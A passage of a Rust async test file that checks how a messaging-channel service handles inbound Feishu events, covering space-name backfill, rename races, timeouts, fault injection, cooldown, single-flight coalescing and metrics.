    own_fake.inject_message(
        RemoteSpaceId::from(oc_forum),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("first forum message"),
        None,
        None,
    );
    own_fake.inject_system_notice(SystemNoticeEvent {
        space_id: RemoteSpaceId::from(oc_sys),
        thread_id: None,
        notice_kind: SystemNoticeKind::SpaceRenamed,
        content: MessageContent::plain("channel created notice"),
        actor: None,
    });

    eventually("all 4 own ext_ws spaces created with metadata", || async {
        own_h
            .env
            .store()
            .read(|r| -> steve_channels::ChannelResult<bool> {
                let mut ready = true;
                for ext in [oc_group, oc_channel, oc_forum, oc_sys] {
                    if spaces::find_as(r, WS, &own_conn, ext, Some("feishu"))?.is_none() {
                        ready = false;
                    }
                }
                Ok(ready)
            })
            .unwrap()
    })
    .await;

    own_h
        .env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            for (ext, expected_name, expected_db_kind, expected_out_kind) in [
                (oc_group, "架构评审群", "group", "group"),
                (oc_channel, "发布公告", "channel", "topic_group"),
                (oc_forum, "技术论坛", "channel", "topic_group"),
                (oc_sys, "系统通知频道", "channel", "topic_group"),
            ] {
                let sp = spaces::find_as(r, WS, &own_conn, ext, Some("feishu"))?
                    .unwrap_or_else(|| panic!("missing space {ext}"));
                assert_eq!(sp.name, expected_name, "DB name for {ext}");
                assert_eq!(sp.kind, expected_db_kind, "DB kind for {ext}");
                let out = spaces::out(r, &sp)?;
                assert_eq!(out.title, expected_name, "spaces::out title for {ext}");
                assert_eq!(out.kind, expected_out_kind, "spaces::out kind for {ext}");
            }
            Ok(())
        })
        .unwrap();

    // 2. `ext_ws.bot` (`.adapter(...)`): `Channel` first message + `Group` system notice.
    let bot_h = Harness::new();
    let bot_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    bot_fake.set_platform_code("feishu");
    bot_fake.set_capabilities(audience_metadata_only_caps(
        CapabilityProfile::FullBot.capabilities(),
    ));

    let oc_bot_channel = "oc_02000000000000000000000000000001";
    let oc_bot_sys = "oc_02000000000000000000000000000002";
    bot_fake.upsert_space(
        space_meta(oc_bot_channel, V2SpaceKind::Channel, "机器人话题群"),
        Vec::new(),
        false,
    );
    bot_fake.upsert_space(
        space_meta(oc_bot_sys, V2SpaceKind::Group, "机器人通知群"),
        Vec::new(),
        false,
    );

    let bot_srv = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, bot_fake.clone())
        .await
        .expect("start bot ws server");
    let bot_conn = bot_h
        .connect_ws(
            ext_ws::BOT_ADAPTER,
            &bot_srv.ws_url(),
            DEFAULT_TEST_WS_TOKEN,
        )
        .await;
    eventually("bot ws driver registered and subscribed", || async {
        bot_h.channels.drivers().get(&bot_conn).is_some() && bot_fake.subscriber_count() > 0
    })
    .await;

    bot_fake.inject_message(
        RemoteSpaceId::from(oc_bot_channel),
        PrincipalRef::human(DEFAULT_PEER_ID, "Bob"),
        ActorOrigin::Peer,
        MessageContent::plain("first bot channel msg"),
        None,
        None,
    );
    bot_fake.inject_system_notice(SystemNoticeEvent {
        space_id: RemoteSpaceId::from(oc_bot_sys),
        thread_id: None,
        notice_kind: SystemNoticeKind::SpaceRenamed,
        content: MessageContent::plain("bot system notice"),
        actor: None,
    });

    eventually("bot ext_ws spaces created with metadata", || async {
        bot_h
            .env
            .store()
            .read(|r| -> steve_channels::ChannelResult<bool> {
                let s1 = spaces::find_as(r, WS, &bot_conn, oc_bot_channel, Some("feishu"))?;
                let s2 = spaces::find_as(r, WS, &bot_conn, oc_bot_sys, Some("feishu"))?;
                Ok(s1.is_some() && s2.is_some())
            })
            .unwrap()
    })
    .await;

    bot_h
        .env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            for (ext, expected_name, expected_db_kind, expected_out_kind) in [
                (oc_bot_channel, "机器人话题群", "channel", "topic_group"),
                (oc_bot_sys, "机器人通知群", "group", "group"),
            ] {
                let sp = spaces::find_as(r, WS, &bot_conn, ext, Some("feishu"))?
                    .unwrap_or_else(|| panic!("missing bot space {ext}"));
                assert_eq!(sp.name, expected_name, "DB name for {ext}");
                assert_eq!(sp.kind, expected_db_kind, "DB kind for {ext}");
                let out = spaces::out(r, &sp)?;
                assert_eq!(out.title, expected_name, "spaces::out title for {ext}");
                assert_eq!(out.kind, expected_out_kind, "spaces::out kind for {ext}");
            }
            Ok(())
        })
        .unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn inbound_v2_empty_space_backfill_cas_timeout_failures_and_metrics() {
    let _metric_guard = metric_test_lock().await;
    let counts = ensure_metric_recorder();
    let h = Harness::new();
    let inner = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    inner.set_platform_code("feishu");
    inner.set_capabilities(audience_metadata_only_caps(
        CapabilityProfile::DelegatedUser.capabilities(),
    ));

    // Seed connection row without flushing events into `ConnectionRuntime` so `FaultySpaceDriver`
    // owns the registered `BoundDriver`.
    let bootstrap_srv = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, inner.clone())
        .await
        .expect("start bootstrap ws server");
    let mut fields = BTreeMap::new();
    fields.insert(
        ext_ws::URL.to_string(),
        Zeroizing::new(bootstrap_srv.ws_url()),
    );
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create conn")
        .id;
    let _ = h.env.take_events();
    drop(bootstrap_srv);

    let faulty = Arc::new(FaultySpaceDriver::new(inner.clone()));
    let bound = v2_session::register_v2_driver(
        &h.channels,
        WS,
        &conn,
        faulty.clone(),
        Duration::from_secs(5),
    )
    .await
    .expect("register FaultySpaceDriver");
    let now = h.channels.now();

    let env_msg = |ev_id: &str, space: &str, text: &str, offset: i64| InboundEnvelope {
        event_id: EventId::new(ev_id),
        cursor: None,
        occurred_at: TimestampMs::new(now + offset),
        time_precision_ms: 1,
        received_at: TimestampMs::new(now + offset),
        payload: InboundEvent::MessageCreated(MessageCreatedEvent {
            locator: MessageLocator::from_platform(
                RemoteSpaceId::from(space),
                PlatformMessageId::new(format!("om_{ev_id}")),
            ),
            thread_id: None,
            root_locator: None,
            reply_to: None,
            sender: PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
            actor_origin: ActorOrigin::Peer,
            content: MessageContent::plain(text),
            created_at: TimestampMs::new(now + offset),
            edited_at: None,
            mentions_self: false,
            is_backfill: false,
            reactions: Vec::new(),
            deleted: None,
        }),
    };

    let seed_empty_space = |ext: &str| {
        h.env
            .store()
            .write(|w| {
                let (sp, created) = spaces::locate_or_create(
                    w,
                    &NewSpace {
                        ws: WS,
                        system_id: ext_ws::SYSTEM,
                        connection_id: &conn,
                        kind: SpaceKind::Group,
                        external_id: ext,
                        name: "",
                        member_count: 0,
                        bot_count: None,
                        has_external: false,
                        membership_verified_conn: None,
                        participation_mode: steve_types::ParticipationMode::Active,
                        now,
                        platform: Some("feishu"),
                    },
                )?;
                assert!(created);
                Ok::<_, steve_modules::ApiError>(sp)
            })
            .expect("seed empty space")
    };

    // a) Existing empty-name space backfills name + kind on MessageCreated (`can_list_members: false`).
    let oc_backfill_msg = "oc_03000000000000000000000000000001";
    let _ = seed_empty_space(oc_backfill_msg);
    inner.upsert_space(
        space_meta(oc_backfill_msg, V2SpaceKind::Channel, "补齐群名"),
        Vec::new(),
        false,
    );
    let out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_bf_1", oc_backfill_msg, "hello backfill", 1),
        Duration::from_secs(1),
    )
    .await
    .expect("message backfill");
    assert!(matches!(
        out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_backfill_msg, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "补齐群名");
            assert_eq!(sp.kind, "channel");
            Ok(())
        })
        .unwrap();

    // b) Existing empty-name space backfills name + kind on SystemNotice (`can_list_members: false`).
    let oc_backfill_sys = "oc_03000000000000000000000000000002";
    let _ = seed_empty_space(oc_backfill_sys);
    inner.upsert_space(
        space_meta(oc_backfill_sys, V2SpaceKind::Forum, "通知补齐群"),
        Vec::new(),
        false,
    );
    let sys_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_sys_bf_1"),
            cursor: None,
            occurred_at: TimestampMs::new(now + 2),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now + 2),
            payload: InboundEvent::SystemNotice(SystemNoticeEvent {
                space_id: RemoteSpaceId::from(oc_backfill_sys),
                thread_id: None,
                notice_kind: SystemNoticeKind::SpaceRenamed,
                content: MessageContent::plain("notice backfill"),
                actor: None,
            }),
        },
        Duration::from_secs(1),
    )
    .await
    .expect("system notice backfill");
    assert!(matches!(sys_out, InboundV2Outcome::SystemNotice { .. }));
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_backfill_sys, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "通知补齐群");
            assert_eq!(sp.kind, "channel");
            Ok(())
        })
        .unwrap();

    // c) TOCTOU guard: concurrent `rename_only` while `get_space` is in flight wins cleanly.
    let oc_cas = "oc_03000000000000000000000000000003";
    let cas_sp = seed_empty_space(oc_cas);
    inner.upsert_space(
        space_meta(oc_cas, V2SpaceKind::Group, "旧群名"),
        Vec::new(),
        false,
    );
    let entered = Arc::new(tokio::sync::Notify::new());
    let release = Arc::new(tokio::sync::Notify::new());
    faulty.set_fault(
        oc_cas,
        GetSpaceFault::Barrier {
            entered: entered.clone(),
            release: release.clone(),
        },
    );
    let before_stale = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "stale")],
    );
    let ch_clone = h.channels.clone();
    let bound_clone = bound.clone();
    let env_cas = env_msg("ev_cas_1", oc_cas, "msg during concurrent rename", 3);
    let handle = tokio::spawn(async move {
        inbound_v2::handle_envelope_with_timeout(
            &ch_clone,
            WS,
            &bound_clone,
            env_cas,
            Duration::from_secs(2),
        )
        .await
    });
    entered.notified().await;
    h.env
        .store()
        .write(|w| {
            steve_store::channel_spaces::registration::rename_only(
                w,
                &cas_sp.id,
                "并发新群名",
                cas_sp.updated + 10,
            )
        })
        .expect("concurrent rename_only");
    release.notify_one();
    let cas_res = handle.await.expect("join").expect("cas inbound");
    assert!(matches!(
        cas_res,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_cas, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "并发新群名");
            Ok(())
        })
        .unwrap();
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "stale")],
        ) - before_stale,
        1
    );

    // d) Timeout fail-open: slow `get_space` hits `call_timeout` promptly without dropping message.
    let oc_timeout = "oc_03000000000000000000000000000004";
    inner.upsert_space(
        space_meta(oc_timeout, V2SpaceKind::Channel, "超时群名"),
        Vec::new(),
        false,
    );
    faulty.set_fault(oc_timeout, GetSpaceFault::Delay(Duration::from_millis(250)));
    let before_timeout = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "timeout")],
    );
    let t0 = std::time::Instant::now();
    let to_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_to_1", oc_timeout, "msg on timeout", 4),
        Duration::from_millis(50),
    )
    .await
    .expect("timeout inbound");
    assert!(t0.elapsed() < Duration::from_secs(1));
    assert!(matches!(
        to_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_timeout, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "");
            assert_eq!(sp.kind, "group");
            Ok(())
        })
        .unwrap();
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "timeout")],
        ) - before_timeout,
        1
    );

    // e) RPC error and mismatched `space_id`: fail-open storage + metric counters.
    let oc_err = "oc_03000000000000000000000000000005";
    let oc_mismatch = "oc_03000000000000000000000000000006";
    inner.upsert_space(
        space_meta(oc_err, V2SpaceKind::Group, "出错群名"),
        Vec::new(),
        false,
    );
    inner.upsert_space(
        space_meta(oc_mismatch, V2SpaceKind::Channel, "串号群名"),
        Vec::new(),
        false,
    );
    faulty.set_fault(oc_err, GetSpaceFault::Error);
    faulty.set_fault(oc_mismatch, GetSpaceFault::Mismatch);

    let before_err = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "error")],
    );
    let before_mismatch = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "mismatch")],
    );
    let err_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_err_1", oc_err, "msg on error", 5),
        Duration::from_secs(1),
    )
    .await
    .expect("err inbound");
    assert!(matches!(
        err_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    let mm_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_mm_1", oc_mismatch, "msg on mismatch", 6),
        Duration::from_secs(1),
    )
    .await
    .expect("mismatch inbound");
    assert!(matches!(
        mm_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_mismatch, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "");
            assert_eq!(sp.kind, "group");
            Ok(())
        })
        .unwrap();
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "error")],
        ) - before_err,
        1
    );
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "mismatch")],
        ) - before_mismatch,
        1
    );

    // f) Member sync failure: `list_members` errors are logged and counted instead of dropped.
    let oc_mem_fail = "oc_03000000000000000000000000000007";
    inner.upsert_space(
        space_meta(oc_mem_fail, V2SpaceKind::Group, "成员失败群"),
        Vec::new(),
        false,
    );
    let mut caps_with_members = bound.hello().capabilities;
    caps_with_members.audience = CapabilityState::available(AudienceSpec {
        can_list_spaces: false,
        can_list_members: true,
        reports_member_count: true,
        reports_external_boundary: false,
        receives_membership_events: false,
        cross_app_keys: Vec::new(),
    });
    bound.update_capabilities(caps_with_members.clone());
    inner.set_capabilities(caps_with_members);
    faulty.set_fail_list_members(true);

    let before_msg_list_err = metric_count(
        counts,
        "steve_channel_v2_member_sync_failures_total",
        &[
            ("source", "message_created"),
            ("reason", "list_members_error"),
        ],
    );
    let before_member_sync_err = metric_count(
        counts,
        "steve_channel_v2_member_sync_failures_total",
        &[("source", "member_sync"), ("reason", "list_members_error")],
    );
    let before_incomplete = metric_count(
        counts,
        "steve_channel_v2_member_sync_failures_total",
        &[("source", "message_created"), ("reason", "incomplete")],
    );
    let before_member_failures_total =
        metric_sum(counts, "steve_channel_v2_member_sync_failures_total");
    let mem_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_mem_1", oc_mem_fail, "msg with member sync err", 7),
        Duration::from_secs(1),
    )
    .await
    .expect("member sync err inbound");
    assert!(matches!(
        mem_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_mem_fail, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "成员失败群");
            Ok(())
        })
        .unwrap();
    // SF3: one background member-sync failure increments `steve_channel_v2_member_sync_failures_total` once.
    steve_runtime::testkit::eventually("background group member sync failure recorded", || async {
        metric_count(
            counts,
            "steve_channel_v2_member_sync_failures_total",
            &[
                ("source", "message_created"),
                ("reason", "list_members_error"),
            ],
        ) - before_msg_list_err
            == 1
    })
    .await;
    // SF2: prefetched `SpaceMetadata` is reused by `run_member_sync_v2`, so `get_space` runs once.
    assert_eq!(faulty.get_space_calls(oc_mem_fail), 1);
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_member_sync_failures_total",
            &[("source", "member_sync"), ("reason", "list_members_error")],
        ) - before_member_sync_err,
        0
    );
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_member_sync_failures_total",
            &[("source", "message_created"), ("reason", "incomplete")],
        ) - before_incomplete,
        0
    );
    assert_eq!(
        metric_sum(counts, "steve_channel_v2_member_sync_failures_total")
            - before_member_failures_total,
        1
    );
}

async fn create_v2_conn(h: &Harness, adapter: &str, inner: Arc<FakeChannelDriver>) -> String {
    let bootstrap_srv = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, inner)
        .await
        .expect("start bootstrap ws server");
    let mut fields = BTreeMap::new();
    fields.insert(
        ext_ws::URL.to_string(),
        Zeroizing::new(bootstrap_srv.ws_url()),
    );
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), adapter, &fields, json!({}))
        .await
        .expect("create conn")
        .id;
    let _ = h.env.take_events();
    drop(bootstrap_srv);
    conn
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn inbound_v2_prefetch_cooldown_single_flight_circuit_breaker_and_single_count() {
    let _metric_guard = metric_test_lock().await;
    let counts = ensure_metric_recorder();
    assert_eq!(
        v2_session::V2_SPACE_PREFETCH_TIMEOUT,
        Duration::from_secs(3)
    );

    let h = Harness::new();

    let now = h.channels.now();
    let env_msg = |ev_id: &str, space: &str, text: &str, offset: i64| InboundEnvelope {
        event_id: EventId::new(ev_id),
        cursor: None,
        occurred_at: TimestampMs::new(now + offset),
        time_precision_ms: 1,
        received_at: TimestampMs::new(now + offset),
        payload: InboundEvent::MessageCreated(MessageCreatedEvent {
            locator: MessageLocator::from_platform(
                RemoteSpaceId::from(space),
                PlatformMessageId::new(format!("om_{ev_id}")),
            ),
            thread_id: None,
            root_locator: None,
            reply_to: None,
            sender: PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
            actor_origin: ActorOrigin::Peer,
            content: MessageContent::plain(text),
            created_at: TimestampMs::new(now + offset),
            edited_at: None,
            mentions_self: false,
            is_backfill: false,
            reactions: Vec::new(),
            deleted: None,
        }),
    };

    let inner = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    inner.set_platform_code("feishu");
    inner.set_capabilities(audience_metadata_only_caps(
        CapabilityProfile::DelegatedUser.capabilities(),
    ));
    let conn = create_v2_conn(&h, ext_ws::ADAPTER, inner.clone()).await;
    let faulty = Arc::new(FaultySpaceDriver::new(inner.clone()));
    let bound = v2_session::register_v2_driver(
        &h.channels,
        WS,
        &conn,
        faulty.clone(),
        Duration::from_secs(5),
    )
    .await
    .expect("register FaultySpaceDriver");

    // 1. Hanging `get_space`: N=5 sequential messages to one unknown space pay at most one short
    //    timeout total; subsequent messages hit cooldown without invoking the driver.
    let oc_hang = "oc_04000000000000000000000000000001";
    inner.upsert_space(
        space_meta(oc_hang, V2SpaceKind::Group, "挂起未知群"),
        Vec::new(),
        false,
    );
    faulty.set_fault(oc_hang, GetSpaceFault::Delay(Duration::from_secs(5)));

    let before_timeout = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "timeout")],
    );
    let before_cooldown = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "cooldown")],
    );
    let t_hang = std::time::Instant::now();
    for i in 1..=5_i64 {
        let out = inbound_v2::handle_envelope_with_timeout(
            &h.channels,
            WS,
            &bound,
            env_msg(&format!("ev_hang_{i}"), oc_hang, "hang msg", i),
            Duration::from_millis(80),
        )
        .await
        .expect("hanging inbound fail-open");
        assert!(matches!(
            out,
            InboundV2Outcome::StoredMessage {
                duplicate: false,
                ..
            }
        ));
    }
    assert!(
        t_hang.elapsed() < Duration::from_millis(400),
        "N=5 messages exceeded one short timeout budget: {:?}",
        t_hang.elapsed()
    );
    assert_eq!(faulty.get_space_calls(oc_hang), 1);
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "timeout")],
        ) - before_timeout,
        1
    );
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "cooldown")],
        ) - before_cooldown,
        4
    );

    // 2. A second distinct unknown space is unaffected by `oc_hang` cooldown.
    let oc_healthy = "oc_04000000000000000000000000000002";
    inner.upsert_space(
        space_meta(oc_healthy, V2SpaceKind::Channel, "正常未冷却群"),
        Vec::new(),
        false,
    );
    let healthy_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_healthy_1", oc_healthy, "healthy msg", 10),
        Duration::from_secs(1),
    )
    .await
    .expect("healthy inbound");
    assert!(matches!(
        healthy_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty.get_space_calls(oc_healthy), 1);
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_healthy, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "正常未冷却群");
            assert_eq!(sp.kind, "channel");
            Ok(())
        })
        .unwrap();

    // 3. Empty-name `get_space` response also enters cooldown for subsequent messages.
    let oc_empty = "oc_04000000000000000000000000000003";
    inner.upsert_space(
        space_meta(oc_empty, V2SpaceKind::Channel, ""),
        Vec::new(),
        false,
    );
    let before_empty_ok = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "ok")],
    );
    let before_empty_cd = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "cooldown")],
    );
    for idx in 1..=2_i64 {
        let out = inbound_v2::handle_envelope_with_timeout(
            &h.channels,
            WS,
            &bound,
            env_msg(
                &format!("ev_empty_{idx}"),
                oc_empty,
                "empty name msg",
                20 + idx,
            ),
            Duration::from_secs(1),
        )
        .await
        .expect("empty name inbound");
        assert!(matches!(
            out,
            InboundV2Outcome::StoredMessage {
                duplicate: false,
                ..
            }
        ));
    }
    assert_eq!(faulty.get_space_calls(oc_empty), 1);
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "ok")],
        ) - before_empty_ok,
        1
    );
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "cooldown")],
        ) - before_empty_cd,
        1
    );

    // 4. Concurrent in-flight single-flight: two concurrent messages coalesce into one `get_space`.
    let oc_sf = "oc_04000000000000000000000000000004";
    inner.upsert_space(
        space_meta(oc_sf, V2SpaceKind::Group, "单飞并发群"),
        Vec::new(),
        false,
    );
    let sf_entered = Arc::new(tokio::sync::Notify::new());
    let sf_release = Arc::new(tokio::sync::Notify::new());
    faulty.set_fault(
        oc_sf,
        GetSpaceFault::Barrier {
            entered: sf_entered.clone(),
            release: sf_release.clone(),
        },
    );
    let before_coalesced = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "coalesced")],
    );
    let ch_sf = h.channels.clone();
    let bound_sf = bound.clone();
    let env_sf_1 = env_msg("ev_sf_1", oc_sf, "sf leader", 31);
    let task_sf_1 = tokio::spawn(async move {
        inbound_v2::handle_envelope_with_timeout(
            &ch_sf,
            WS,
            &bound_sf,
            env_sf_1,
            Duration::from_secs(2),
        )
        .await
    });
    sf_entered.notified().await;
    let fut_sf_2 = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound,
        env_msg("ev_sf_2", oc_sf, "sf follower", 32),
        Duration::from_secs(2),
    );
    tokio::pin!(fut_sf_2);
    // Poll the follower once up to its `watch::Receiver::wait_for` wait so coalescing is deterministic.
    tokio::select! {
        biased;
        _ = &mut fut_sf_2 => panic!("single-flight follower completed before leader release"),
        _ = std::future::ready(()) => {}
    }
    sf_release.notify_one();
    let (res_sf_1, res_sf_2) = tokio::join!(task_sf_1, fut_sf_2);
    assert!(matches!(
        res_sf_1
            .expect("join sf leader")
            .expect("sf leader outcome"),
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert!(matches!(
        res_sf_2.expect("sf follower outcome"),
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty.get_space_calls(oc_sf), 1);
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "coalesced")],
        ) - before_coalesced,
        1
    );
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn, oc_sf, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "单飞并发群");
            Ok(())
        })
        .unwrap();

    // 5. `CapabilityUnsupported` session circuit breaker: skips `get_space` across subsequent
    //    spaces on the same session and resets when a fresh session registers.
    let inner_u = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    inner_u.set_platform_code("feishu");
    inner_u.set_self_principal(PrincipalRef::human("ou_unsup_owner", "UnsupOwner"));
    inner_u.set_capabilities(audience_metadata_only_caps(
        CapabilityProfile::DelegatedUser.capabilities(),
    ));
    let conn_u = create_v2_conn(&h, ext_ws::ADAPTER, inner_u.clone()).await;
    assert_ne!(conn_u, conn);
    let faulty_u = Arc::new(FaultySpaceDriver::new(inner_u.clone()));
    let bound_u = v2_session::register_v2_driver(
        &h.channels,
        WS,
        &conn_u,
        faulty_u.clone(),
        Duration::from_secs(5),
    )
    .await
    .expect("register unsupported test driver");

    let oc_u1 = "oc_04000000000000000000000000000005";
    let oc_u2 = "oc_04000000000000000000000000000006";
    inner_u.upsert_space(
        space_meta(oc_u2, V2SpaceKind::Group, "新会话恢复群"),
        Vec::new(),
        false,
    );
    faulty_u.set_fault(oc_u1, GetSpaceFault::Unsupported);

    let before_unsupported = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "unsupported")],
    );
    let before_circuit_open = metric_count(
        counts,
        "steve_channel_v2_space_metadata_fetch_total",
        &[("source", "message_created"), ("result", "circuit_open")],
    );
    let u1_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_u,
        env_msg("ev_u_1", oc_u1, "unsupported first", 41),
        Duration::from_secs(1),
    )
    .await
    .expect("unsupported first inbound");
    assert!(matches!(
        u1_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert!(bound_u.is_get_space_unsupported());
    assert_eq!(faulty_u.get_space_calls(oc_u1), 1);
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "unsupported")],
        ) - before_unsupported,
        1
    );

    let u2_blocked = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_u,
        env_msg("ev_u_2", oc_u2, "circuit open skipped", 42),
        Duration::from_secs(1),
    )
    .await
    .expect("circuit open inbound");
    assert!(matches!(
        u2_blocked,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty_u.get_space_calls(oc_u2), 0);
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_space_metadata_fetch_total",
            &[("source", "message_created"), ("result", "circuit_open")],
        ) - before_circuit_open,
        1
    );

    let bound_u_fresh = v2_session::register_v2_driver(
        &h.channels,
        WS,
        &conn_u,
        faulty_u.clone(),
        Duration::from_secs(5),
    )
    .await
    .expect("register fresh BoundDriver");
    assert!(!bound_u_fresh.is_get_space_unsupported());
    let u2_recovered = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_u_fresh,
        env_msg("ev_u_3", oc_u2, "fresh session ok", 43),
        Duration::from_secs(1),
    )
    .await
    .expect("fresh session inbound");
    assert!(matches!(
        u2_recovered,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty_u.get_space_calls(oc_u2), 1);
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn_u, oc_u2, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "新会话恢复群");
            Ok(())
        })
        .unwrap();

    // 6. SF2 (`ext_ws::BOT_ADAPTER`): first message calls `get_space` strictly once on both
    //    success and timeout, without a redundant call inside `describe_inbound`, and reuses
    //    prefetched metadata when `can_list_members` is enabled.
    let inner_bot = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    inner_bot.set_platform_code("feishu");
    inner_bot.set_capabilities(audience_metadata_only_caps(
        CapabilityProfile::FullBot.capabilities(),
    ));
    let conn_bot = create_v2_conn(&h, ext_ws::BOT_ADAPTER, inner_bot.clone()).await;
